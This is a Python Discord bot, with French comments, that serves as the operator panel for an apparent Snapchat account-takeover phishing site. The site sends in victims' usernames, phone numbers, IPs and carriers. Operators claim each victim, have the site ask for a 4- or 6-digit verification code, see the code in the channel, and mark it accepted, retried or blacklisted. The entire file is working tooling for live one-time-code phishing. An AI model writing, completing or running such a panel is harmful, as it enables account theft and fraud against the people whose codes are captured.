import os
import time
import asyncio
import requests
import discord
from discord.ext import commands
from aiohttp import web as aweb
from dotenv import load_dotenv
import database as D

load_dotenv()
D.init_db()

TOKEN = os.getenv("ADMIN_BOT_TOKEN")
GUILD = int(os.getenv("ADMIN_GUILD_ID", "0"))
SALON_NUMS = int(os.getenv("SALON_NUMS", "0"))
SALON_LOGS = int(os.getenv("SALON_LOGS", "0"))
WEB = f"http://127.0.0.1:{os.environ.get('PORT', '5000')}"
INTERNAL_SECRET = os.getenv("INTERNAL_SECRET", "")

COLOR_GOLD = 0xFFE600
COLOR_GREEN = 0x4ADE80
COLOR_RED = 0xFF3B3B
COLOR_BLUE = 0x5865F2
COLOR_GRAY = 0x2B2D31

# On stocke : sid -> (parent_view, user, message)
CLAIMED = {}

intents = discord.Intents.default()
intents.message_content = True
intents.members = True
bot = commands.Bot(command_prefix="!", intents=intents)

async def notify_web(sid: str, state: str) -> bool:
    headers = {}
    if INTERNAL_SECRET: headers["X-Internal-Secret"] = INTERNAL_SECRET
    def _do_request():
        try:
            r = requests.post(f"{WEB}/internal/set_state", json={"sid": sid, "state": state}, headers=headers, timeout=5)
            return r.status_code == 200
        except: return False
    return await asyncio.to_thread(_do_request)

def _notif_embed(ok: bool, message: str) -> discord.Embed:
    if ok: return discord.Embed(title="✅ Succès", description=message, color=COLOR_GREEN)
    return discord.Embed(title="❌ Erreur", description="Impossible de contacter le site.", color=COLOR_RED)

# ---------- Vue 3 : Code reçu (Boutons OK/KO) ----------
class ViewDM2(discord.ui.View):
    def __init__(self, parent_view):
        super().__init__(timeout=3600)
        self.p = parent_view

    async def _act(self, itx, state: str, message: str):
        await itx.response.defer(ephemeral=True)
        ok = await notify_web(self.p.sid, state)
        
        if ok:
            emb = itx.message.embeds[0]
            if state == "code_ok":
                emb.color = COLOR_GREEN
                emb.description = f"✅ Code validé par {itx.user.mention} !"
            elif state == "need_again":
                emb.color = COLOR_RED
                emb.description = f"❌ Code refusé par {itx.user.mention}."
            elif state == "banned":
                emb.color = COLOR_RED
                emb.description = f"⛔ Blacklisté par {itx.user.mention}."
            
            await itx.message.edit(embed=emb, view=None) # On enlève les boutons

        await itx.followup.send(embed=_notif_embed(ok, message if ok else ""), ephemeral=True)

    @discord.ui.button(label="✅ Code OK", style=discord.ButtonStyle.success)
    async def code_ok(self, itx, btn): await self._act(itx, "code_ok", "L'utilisateur a été validé.")
    @discord.ui.button(label="❌ Code KO", style=discord.ButtonStyle.danger)
    async def code_ko(self, itx, btn): await self._act(itx, "need_again", "L'utilisateur doit réessayer.")
    @discord.ui.button(label="⛔ Blacklist", style=discord.ButtonStyle.danger)
    async def bl(self, itx, btn):
        D.add_blacklist("phone", self.p.phone)
        D.add_blacklist("ip", self.p.ip)
        await self._act(itx, "banned", "Le numéro et l'IP ont été bannis.")

# ---------- Vue 2 : Choix de la longueur du code ----------
class ViewDM1(discord.ui.View):
    def __init__(self, parent_view):
        super().__init__(timeout=3600)
        self.p = parent_view

    async def _act(self, itx, state: str, message: str):
        await itx.response.defer(ephemeral=True)
        ok = await notify_web(self.p.sid, state)
        
        if ok:
            # On transforme le message pour indiquer qu'on attend le code
            emb = itx.message.embeds[0]
            emb.color = COLOR_GRAY
            emb.description = f"Pris en charge par {itx.user.mention}.\n⏳ **En attente du code de la part du client...**"
            await itx.message.edit(embed=emb, view=None)

        await itx.followup.send(embed=_notif_embed(ok, message if ok else ""), ephemeral=True)

    @discord.ui.button(label="Code 4 chiffres", style=discord.ButtonStyle.primary)
    async def c4(self, itx, btn): await self._act(itx, "need4", "Attente d'un code à 4 chiffres.")
    @discord.ui.button(label="Code 6 chiffres", style=discord.ButtonStyle.primary)
    async def c6(self, itx, btn): await self._act(itx, "need6", "Attente d'un code à 6 chiffres.")
    @discord.ui.button(label="📵 Numéro incorrect", style=discord.ButtonStyle.secondary)
    async def bad(self, itx, btn): await self._act(itx, "retry_phone", "L'utilisateur doit re-saisir son numéro.")

# ---------- Vue 1 : Message initial avec le bouton Récupérer ----------
class NumeroView(discord.ui.View):
    def __init__(self, sid, snap, phone, ip, operator):
        super().__init__(timeout=3600)
        self.sid, self.snap, self.phone, self.ip, self.operator = sid, snap, phone, ip, operator
        self.taken = False

    @discord.ui.button(label="📥 Récupérer", style=discord.ButtonStyle.green)
    async def take(self, itx, btn):
        if self.taken: return await itx.response.send_message("Déjà récupéré.", ephemeral=True)
        self.taken = True
        
        # On sauvegarde le message pour l'utiliser plus tard
        CLAIMED[self.sid] = (self, itx.user, itx.message)
        
        # On prépare les boutons de choix du code
        v = ViewDM1(self)
        
        # On modifie le message principal
        emb = itx.message.embeds[0]
        emb.color = COLOR_BLUE
        emb.description = f"Pris en charge par {itx.user.mention}.\nChoisissez la longueur du code à demander :"
        
        # Masquer le numéro de téléphone
        for i, field in enumerate(emb.fields):
            if "Téléphone" in field.name:
                masked = self.phone[:4] + " ** ** ** " + self.phone[-2:]
                emb.set_field_at(i, name="📞 Téléphone", value=f"`{masked}`", inline=True)
                
        await itx.message.edit(embed=emb, view=v)
        await itx.response.send_message("Récupéré. Choisis l'action dans le message.", ephemeral=True)

# ---------- HTTP interne ----------
async def new_numero(request):
    data = await request.json()
    ch = bot.get_channel(SALON_NUMS)
    if ch:
        v = NumeroView(data["sid"], data["snap"], data["phone"], data["ip"], data.get("operator", "inconnu"))
        emb = discord.Embed(title="📥 Nouveau numéro", color=COLOR_GOLD)
        emb.add_field(name="👤 Pseudo Snap", value=f"`{data['snap']}`", inline=True)
        emb.add_field(name="📞 Téléphone", value=f"`{data['phone']}`", inline=True)
        emb.add_field(name="📡 Opérateur", value=f"`{data.get('operator', 'inconnu').capitalize()}`", inline=True)
        await ch.send(content="@everyone 🔔 Nouveau numéro !", embed=emb, view=v)
    else:
        print(f"[bot_admin] ERREUR : Salon {SALON_NUMS} introuvable.")
    return aweb.json_response({"ok": True, "state": "sent"})

async def code_recu(request):
    data = await request.json()
    sid = data.get("sid")
    code = str(data.get("code", ""))
    
    if sid in CLAIMED:
        parent_view, user, original_msg = CLAIMED[sid]
        v2 = ViewDM2(parent_view)
        
        # On modifie le message pour afficher le code reçu et les boutons OK/KO
        emb = discord.Embed(title="🔑 Code reçu", description=f"Code pour **{parent_view.snap}**", color=COLOR_BLUE)
        emb.add_field(name="Code", value=f"## `{code}`", inline=False)
        emb.add_field(name="📞 Téléphone", value=f"`{parent_view.phone[:4]} ** ** ** {parent_view.phone[-2:]}`", inline=True)
        
        try:
            await original_msg.edit(embed=emb, view=v2)
        except Exception as e:
            print("Impossible d'éditer le message :", e)

    return aweb.json_response({"ok": True, "state": "code_sent"})

async def start_http():
    app = aweb.Application()
    app.router.add_post("/new_numero", new_numero)
    app.router.add_post("/code_recu", code_recu)
    runner = aweb.AppRunner(app)
    await runner.setup()
    site = aweb.TCPSite(runner, "127.0.0.1", 5100)
    await site.start()
    print("[bot_admin] Serveur HTTP interne démarré sur le port 5100.")

@bot.event
async def on_ready():
    print(f"[bot_admin] Connecté en tant que {bot.user}")
    await bot.tree.sync(guild=discord.Object(GUILD))
    asyncio.create_task(start_http())
    ch = bot.get_channel(SALON_NUMS)
    if ch:
        print(f"[bot_admin] Vérification OK : le salon '{ch.name}' a été trouvé.")
    else:
        print(f"[bot_admin] ATTENTION : Impossible de trouver le salon avec l'ID {SALON_NUMS}.")
